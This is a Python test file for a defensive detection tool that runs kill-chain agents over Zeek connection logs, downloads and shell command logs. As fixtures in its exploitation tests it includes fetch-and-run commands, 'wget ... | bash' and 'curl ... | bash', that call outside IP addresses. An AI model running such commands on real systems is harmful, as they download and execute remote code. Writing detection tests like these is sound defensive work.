"""Runner tests: each finding alerts once, a new finding alerts again, and one agent never stops the others."""
import importlib.util
import json
import os
import time
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest

import run_agents
import pytest


@pytest.fixture(autouse=True)
def analyse_every_host(monkeypatch):
    """C2 normally analyses only this machine's own IPs. The test data uses
    made-up IPs, so turn that filter off to get the same result on any machine."""
    monkeypatch.setattr("agents.command_control.c2_agent.local_addresses", lambda: None)

ZEEK_FIELDS = ["ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "proto",
               "service", "duration", "orig_bytes", "resp_bytes", "conn_state"]


def zeek_header() -> str:
    return "#separator \\x09\n" + "\t".join(["#fields", *ZEEK_FIELDS]) + "\n"


def zeek_row(ts, src, dst, port, state="SF", out_bytes=512) -> str:
    values = [f"{ts:.6f}", "C1", src, "50000", dst, str(port), "tcp", "-", "0.1",
              str(out_bytes), "128", state]
    return "\t".join(values) + "\n"


def beacon(src, dst, port, count=10, every=60.0, start=1_760_000_000.0) -> str:
    return "".join(zeek_row(start + i * every, src, dst, port) for i in range(count))


def scan(src, dst, ports, start) -> str:
    return "".join(zeek_row(start + i * 0.01, src, dst, p, state="REJ") for i, p in enumerate(ports))


def alert_lines(path: Path) -> list[dict]:
    return [json.loads(l) for l in path.read_text().splitlines()] if path.exists() else []


@pytest.fixture(autouse=True)
def isolated_state(tmp_path):
    """Keep every test's .state/ in a temp folder, never the repo's."""
    with patch.object(run_agents, "STATE_DIR", tmp_path / ".state"):
        yield


def test_delivery_alerts_once_per_file_version(tmp_path):
    drop = tmp_path / "Downloads"
    drop.mkdir()
    log = tmp_path / "alerts.json"
    with patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(log)}):
        loop = run_agents.DeliveryLoop([drop], state_file=tmp_path / "seen.json", ai_enabled=False)
        (drop / "invoice.pdf.exe").write_text("harmless")
        (drop / "notes.txt").write_text("nothing suspicious here")
        first = loop.run()
        second = loop.run()
        assert len(first) == 1 and second == []
        assert first[0]["evidence"]["file_path"] == str((drop / "invoice.pdf.exe").resolve())

        # a restarted runner remembers what it reported
        restarted = run_agents.DeliveryLoop([drop], state_file=tmp_path / "seen.json", ai_enabled=False)
        assert restarted.run() == []

        # the same name with new content is a new delivery
        time.sleep(1.1)
        (drop / "invoice.pdf.exe").write_text("harmless, but changed")
        assert len(restarted.run()) == 1
    assert len(log.read_text().splitlines()) == 2


def test_installation_waits_for_a_baseline(tmp_path, capsys):
    with patch("installation_agent.baseline.BASELINE_DIR", tmp_path):
        loop = run_agents.InstallationLoop("nobaseline", use_ai=False)
    assert loop.ready is False and loop.run() == []
    assert "main.py baseline" in capsys.readouterr().out


def test_one_failing_agent_does_not_stop_the_runner(tmp_path, capsys):
    with patch.object(run_agents.InstallationLoop, "__init__", lambda self, *a, **k: None), \
         patch.object(run_agents.InstallationLoop, "run", side_effect=RuntimeError("boom")), \
         patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(tmp_path / "a.json")}):
        assert run_agents.main(["--once", "--no-ai", "--conn-log", str(tmp_path / "conn.log"),
                                "--command-log", str(tmp_path / "commands.log")]) == 0
    assert "error: RuntimeError: boom" in capsys.readouterr().out


def test_c2_alerts_once_per_host_destination_and_port(tmp_path):
    conn = tmp_path / "conn.log"
    conn.write_text(zeek_header() + beacon("10.0.0.5", "203.0.113.9", 443))
    log = tmp_path / "alerts.json"
    state = tmp_path / "c2.json"
    with patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(log)}):
        loop = run_agents.C2Loop(conn, state_file=state)
        first = loop.run()
        assert [run_agents.C2Loop.key(a) for a in first] == ["10.0.0.5|203.0.113.9|443"]
        assert loop.run() == []

        # a restarted runner remembers what it reported, even as the beacon keeps going
        with conn.open("a") as f:
            f.write(beacon("10.0.0.5", "203.0.113.9", 443, start=1_760_000_600.0))
        restarted = run_agents.C2Loop(conn, state_file=state)
        assert restarted.run() == []

        # the same host beaconing to a new port is a new channel
        with conn.open("a") as f:
            f.write(beacon("10.0.0.5", "203.0.113.9", 8080))
        assert [run_agents.C2Loop.key(a) for a in restarted.run()] == ["10.0.0.5|203.0.113.9|8080"]
    assert [a["agent"] for a in alert_lines(log)] == ["command_control", "command_control"]


def test_c2_waits_for_the_conn_log(tmp_path, capsys):
    loop = run_agents.C2Loop(tmp_path / "missing.log", state_file=tmp_path / "c2.json")
    assert loop.run() == [] and loop.run() == []
    assert capsys.readouterr().out.count("not found") == 1   # reported once, not every cycle


def test_recon_modules_come_from_the_recon_folder():
    modules = run_agents._import_recon()
    assert all(Path(m.__file__).resolve().parent == run_agents.RECON_DIR for m in modules.values())


def test_recon_thread_alerts_on_new_scans_only(tmp_path):
    conn = tmp_path / "conn.log"
    now = time.time()
    # a scan already in the log when the runner starts must not alert
    conn.write_text(zeek_header() + scan("10.0.0.66", "10.0.0.20", range(1, 26), now - 30))
    log = tmp_path / "alerts.json"
    with patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(log)}):
        recon = run_agents.ReconThread(conn, cooldown=300, poll_seconds=0.05)
        recon.start()
        try:
            assert recon.following.wait(5)
            with conn.open("a") as f:
                f.write(scan("10.0.0.99", "10.0.0.20", range(1, 26), now))
            deadline = time.time() + 5
            while not alert_lines(log) and time.time() < deadline:
                time.sleep(0.05)
        finally:
            recon.stop()
    alerts = alert_lines(log)
    assert [(a["agent"], a["source_ip"]) for a in alerts] == [("recon", "10.0.0.99")]
    assert not recon.is_alive()


def test_flags_turn_agents_off_and_pass_the_recon_cooldown(tmp_path):
    with patch.object(run_agents, "ReconThread") as recon, \
         patch.object(run_agents, "InstallationLoop") as installation, \
         patch.object(run_agents, "C2Loop") as c2, \
         patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(tmp_path / "a.json")}):
        assert run_agents.main(["--once", "--no-installation", "--no-c2", "--no-exploitation",
                                "--recon-cooldown", "30"]) == 0
    assert recon.call_args.kwargs["cooldown"] == 30
    recon.return_value.start.assert_called_once()
    recon.return_value.stop.assert_called_once()
    installation.assert_not_called()
    c2.assert_not_called()


def test_an_agent_that_cannot_start_does_not_stop_the_others(tmp_path, capsys):
    installation = MagicMock()
    installation.return_value.run.return_value = []
    with patch.object(run_agents, "ReconThread", side_effect=ImportError("no detector")), \
         patch.object(run_agents, "InstallationLoop", installation), \
         patch.object(run_agents.C2Loop, "run", side_effect=ValueError("bad log")), \
         patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(tmp_path / "a.json")}):
        assert run_agents.main(["--once", "--conn-log", str(tmp_path / "conn.log"),
                                "--command-log", str(tmp_path / "commands.log")]) == 0
    out = capsys.readouterr().out
    assert "[recon] not running: failed to start: ImportError: no detector" in out
    assert "[c2] error: ValueError: bad log" in out
    installation.return_value.run.assert_called_once()


def test_turning_every_agent_off_exits(tmp_path):
    with patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(tmp_path / "a.json")}):
        assert run_agents.main(["--no-recon", "--no-delivery", "--no-exploitation",
                                "--no-installation", "--no-c2"]) == 1


# --- Exploitation -------------------------------------------------------------
# Gemini is stubbed: analyse_command returns a canned verdict, and the agent's own
# parse_to_json and shared/emit.py turn it into an alert, as on the victim.

MALICIOUS = """MITRE_Technique_ID: T1059.004
MITRE_Technique_Name: Command and Scripting Interpreter: Unix Shell
Severity: HIGH
Confidence: high
Description: Downloads a script and runs it in a shell.
Evidence: wget piped to bash
Recommended_Action: Kill the shell and block the download host."""

BENIGN = """MITRE_Technique_ID: None
MITRE_Technique_Name: None
Severity: LOW
Confidence: high
Description: Lists a directory.
Evidence: ls
Recommended_Action: None needed."""

needs_genai = pytest.mark.skipif(importlib.util.find_spec("google") is None
                                 or importlib.util.find_spec("google.genai") is None,
                                 reason="the exploitation agent needs google-genai installed")


def stub_gemini(key="test-key"):
    """Patch the Gemini call and key; returns (key patch, call patch) for a with-block."""
    from agents.exploitation import agent
    verdict = lambda command: MALICIOUS if "| bash" in command else BENIGN
    return (patch("shared.env.gemini_key", return_value=key),
            patch.object(agent, "analyse_command", side_effect=verdict))


@needs_genai
def test_exploitation_alerts_once_per_new_line(tmp_path):
    commands = tmp_path / "commands.log"
    commands.write_text("wget http://185.220.101.44/old.sh | bash\n")   # history from before the first start
    log, state = tmp_path / "alerts.json", tmp_path / "exploitation.json"
    key, gemini = stub_gemini()
    with key, gemini as analyse, patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(log)}):
        loop = run_agents.ExploitationLoop(commands, state_file=state)
        assert loop.run() == [] and analyse.call_count == 0    # the history is skipped, not sent to Gemini

        with commands.open("a") as f:
            f.write("ls -la\nwget http://185.220.101.44/p.sh | bash\nwhoa")   # last line still being written
        first = loop.run()
        assert [a["source_ip"] for a in first] == ["185.220.101.44"]
        assert analyse.call_count == 2                          # ls and wget, not the half-written line
        assert loop.run() == [] and analyse.call_count == 2    # nothing new, nothing sent

        # a restarted runner carries on from the saved position
        restarted = run_agents.ExploitationLoop(commands, state_file=state)
        with commands.open("a") as f:
            f.write("mi\ncurl -s http://203.0.113.7/i | bash\n")
        assert [a["source_ip"] for a in restarted.run()] == ["203.0.113.7"]
        assert [c.args[0] for c in analyse.call_args_list[2:]] == ["whoami", "curl -s http://203.0.113.7/i | bash"]
    assert [a["agent"] for a in alert_lines(log)] == ["exploitation", "exploitation"]


@needs_genai
def test_exploitation_waits_for_a_key_and_the_log(tmp_path, capsys):
    commands = tmp_path / "commands.log"
    log = tmp_path / "alerts.json"
    key, gemini = stub_gemini(key="")
    with key as gemini_key, gemini as analyse, patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(log)}):
        loop = run_agents.ExploitationLoop(commands, state_file=tmp_path / "exploitation.json")
        assert loop.run() == [] and loop.run() == []
        assert capsys.readouterr().out.count("no Gemini key") == 1     # said once, not every cycle

        gemini_key.return_value = "test-key"
        assert loop.run() == [] and loop.run() == []
        assert capsys.readouterr().out.count("not found") == 1

        # a log created after the runner started is all new, so every line is analysed
        commands.write_text("wget http://185.220.101.44/p.sh | bash\n")
        assert len(loop.run()) == 1
    assert analyse.call_count == 1 and len(alert_lines(log)) == 1


def test_exploitation_failing_does_not_stop_the_runner(tmp_path, capsys):
    installation = MagicMock()
    installation.return_value.run.return_value = []
    with patch.object(run_agents, "ExploitationLoop", side_effect=ImportError("google-genai is not installed")), \
         patch.object(run_agents, "InstallationLoop", installation), \
         patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(tmp_path / "a.json")}):
        assert run_agents.main(["--once", "--no-recon", "--no-c2"]) == 0
    assert "[exploitation] not running: failed to start: ImportError" in capsys.readouterr().out
    installation.return_value.run.assert_called_once()

    with patch.object(run_agents.ExploitationLoop, "__init__", lambda self, *a, **k: None), \
         patch.object(run_agents.ExploitationLoop, "run", side_effect=RuntimeError("boom")), \
         patch.object(run_agents, "InstallationLoop", installation), \
         patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(tmp_path / "a.json")}):
        assert run_agents.main(["--once", "--no-recon", "--no-c2"]) == 0
    assert "[exploitation] error: RuntimeError: boom" in capsys.readouterr().out
    assert installation.return_value.run.call_count == 2


def test_exploitation_flags(tmp_path):
    with patch.object(run_agents, "ExploitationLoop") as exploitation, \
         patch.dict(os.environ, {"AAKCD_ALERT_LOG": str(tmp_path / "a.json")}):
        run_agents.main(["--once", "--no-recon", "--no-installation", "--no-c2",
                         "--command-log", str(tmp_path / "cmds.log"), "--exploitation-every", "2"])
        exploitation.assert_called_once_with(str(tmp_path / "cmds.log"))
        exploitation.return_value.run.assert_called_once()

        exploitation.reset_mock()
        assert run_agents.main(["--once", "--no-recon", "--no-installation", "--no-c2", "--no-exploitation"]) == 1
        exploitation.assert_not_called()
